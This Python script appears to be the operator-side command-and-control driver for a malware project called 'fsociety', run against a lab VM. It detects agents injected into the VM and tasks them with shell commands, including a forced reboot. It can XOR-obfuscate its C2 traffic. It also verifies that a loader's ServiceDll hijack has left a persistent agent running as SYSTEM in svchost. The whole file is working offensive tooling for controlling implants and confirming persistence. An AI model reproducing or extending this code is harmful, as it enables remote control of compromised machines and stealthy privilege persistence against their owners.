#!/usr/bin/env python3
"""Operator-side C2 driver for the lab VM.

Persistence is installed by the elevated loader (fsociety.exe run as admin),
not by a C2 command: see docs/CONTEXT.md and issue #9. The SVC_PERSIST /
SVC_UNPERSIST round-trip previously driven here is removed.

C2-visible checks:
  - the injected agent is registered and answers whoami;
  - (--persist) a SECOND agent running as SYSTEM appears once the loader has
    hijacked a service: this proves the ServiceDll hijack + svchost load worked,
    without touching the VM;
  - (--reboot) the tracked agent re-registers after a reboot.

The VM-side evidence (registry, SCM, WebCache, Defender) is collected
separately by scripts/persistence_vm_check.ps1.

Run with:
  - ./server/fsociety-server running on the host;
  - ports 8080/8081 free.

Usage:
  python3 scripts/persistence_vm_test.py [--agent agent-XXXX]
  python3 scripts/persistence_vm_test.py --persist [--reboot]
"""
import argparse
import http.client
import os
import sys
import time

CTRL_HOST = "127.0.0.1"
CTRL_PORT = 8081


def xor(data, key):
    if not key:
        return data
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


def command_to_http(msg):
    """Map a C2 command string onto an HTTP method/path/body."""
    if msg == "LIST":
        return ("GET", "/list", "")
    if msg.startswith("TASK "):
        return ("POST", "/task", msg[5:])
    if msg.startswith("RESULT "):
        return ("GET", f"/result?id={msg[7:]}", "")
    return None


def ctrl(msg):
    """One controller command = one HTTP request. XOR when FS_TRAFFIC_KEY set."""
    key = os.environ.get("FS_TRAFFIC_KEY", "").encode("utf-8")
    mapped = command_to_http(msg)
    if mapped is None:
        return "<unknown command>"

    method, path, body = mapped
    conn = http.client.HTTPConnection(CTRL_HOST, CTRL_PORT, timeout=5)
    try:
        conn.request(method, path, body=xor(body.encode("utf-8"), key))
        resp = conn.getresponse()
        return xor(resp.read(), key).decode(errors="replace").strip()
    except OSError as exc:
        return f"<conn failed: {exc}>"
    finally:
        conn.close()


def wait_until(fn, timeout=40, interval=1):
    """Poll fn() until it returns true or the timeout elapses."""
    start = time.time()
    while time.time() - start < timeout:
        if fn():
            return True
        time.sleep(interval)
    return False


def list_agents():
    """Return every agent id currently visible in LIST."""
    listing = ctrl("LIST")
    if listing.startswith("<conn failed"):
        return []
    agents = []
    for line in listing.splitlines():
        line = line.strip()
        if line.startswith("agent-"):
            agents.append(line)
    return agents


def detect_agent():
    """Find the first agent id from LIST."""
    agents = list_agents()
    return agents[0] if agents else None


def agent_whoami(agent):
    """TASK whoami on an agent and return the RESULT text (empty on failure)."""
    if ctrl(f"TASK {agent} whoami") != "OK":
        return ""
    result = ""
    for _ in range(8):
        result = ctrl(f"RESULT {agent}")
        if result and result != "NONE":
            return result
        time.sleep(1)
    return ""


def find_system_agent(timeout=120, interval=3):
    """Return the first agent whose whoami reports SYSTEM (svchost-persisted)."""
    start = time.time()
    checked = {}
    while time.time() - start < timeout:
        for agent in list_agents():
            who = checked.get(agent)
            if who is None:
                who = agent_whoami(agent)
                if who:
                    checked[agent] = who
            if who and "system" in who.lower():
                return agent
        time.sleep(interval)
    return None


def main():
    parser = argparse.ArgumentParser(description="fsociety C2 driver")
    parser.add_argument("--agent", help="injected agent id (auto-detected when omitted)")
    parser.add_argument("--persist", action="store_true",
                        help="wait for the persisted svchost (SYSTEM) agent")
    parser.add_argument("--reboot", action="store_true",
                        help="also test reboot re-registration")
    args = parser.parse_args()

    results = []

    def check(name, ok, detail=""):
        results.append((name, ok, detail))
        print(f"{'PASS' if ok else 'FAIL'} - {name}" + (f" ({detail})" if detail else ""),
              flush=True)

    system_agent = None
    agent = args.agent

    if args.persist:
        print("== persistence check ==", flush=True)
        print("   run .\\fsociety.exe elevated in the VM now", flush=True)
        system_agent = find_system_agent()
        check("SYSTEM (persisted) agent detected", system_agent is not None,
              system_agent or "no SYSTEM agent within timeout")
    else:
        if agent is None:
            ok = wait_until(lambda: detect_agent() is not None, 15)
            agent = detect_agent()
            check("agent registered with C2", ok and agent is not None, agent or "")
        if agent is None:
            print("\nNo agent found: is the VM agent running and the C2 reachable?",
                  flush=True)
            sys.exit(1)

        print(f"== injected agent {agent} ==", flush=True)
        check("TASK whoami accepted", ctrl(f"TASK {agent} whoami") == "OK")

        whoami_result = ""

        def got_whoami():
            nonlocal whoami_result
            whoami_result = ctrl(f"RESULT {agent}")
            return bool(whoami_result) and whoami_result != "NONE"

        ok = wait_until(got_whoami, 30)
        check("whoami result received", ok, whoami_result[:80] if ok else whoami_result)

    if args.reboot:
        target = system_agent if system_agent is not None else agent
        if target is None:
            check("reboot re-registration", False, "no agent to track")
        else:
            print("== reboot requested (destructive; VM must be snapshotted) ==", flush=True)
            check("TASK reboot accepted", ctrl(f"TASK {target} shutdown /r /t 0") == "OK")
            check("agent re-registered after reboot",
                  wait_until(lambda: target in ctrl("LIST"), 180, 5))

    failed = [r for r in results if not r[1]]
    print("\n== SUMMARY ==", flush=True)
    for name, ok_, detail in results:
        print(f"  [{'PASS' if ok_ else 'FAIL'}] {name}", flush=True)
    print(f"{len(results) - len(failed)}/{len(results)} checks OK", flush=True)
    print("\nNote: VM-side evidence (registry, SCM, Defender) is collected with "
          "scripts/persistence_vm_check.ps1 in the VM.", flush=True)
    sys.exit(1 if failed else 0)


if __name__ == "__main__":
    main()
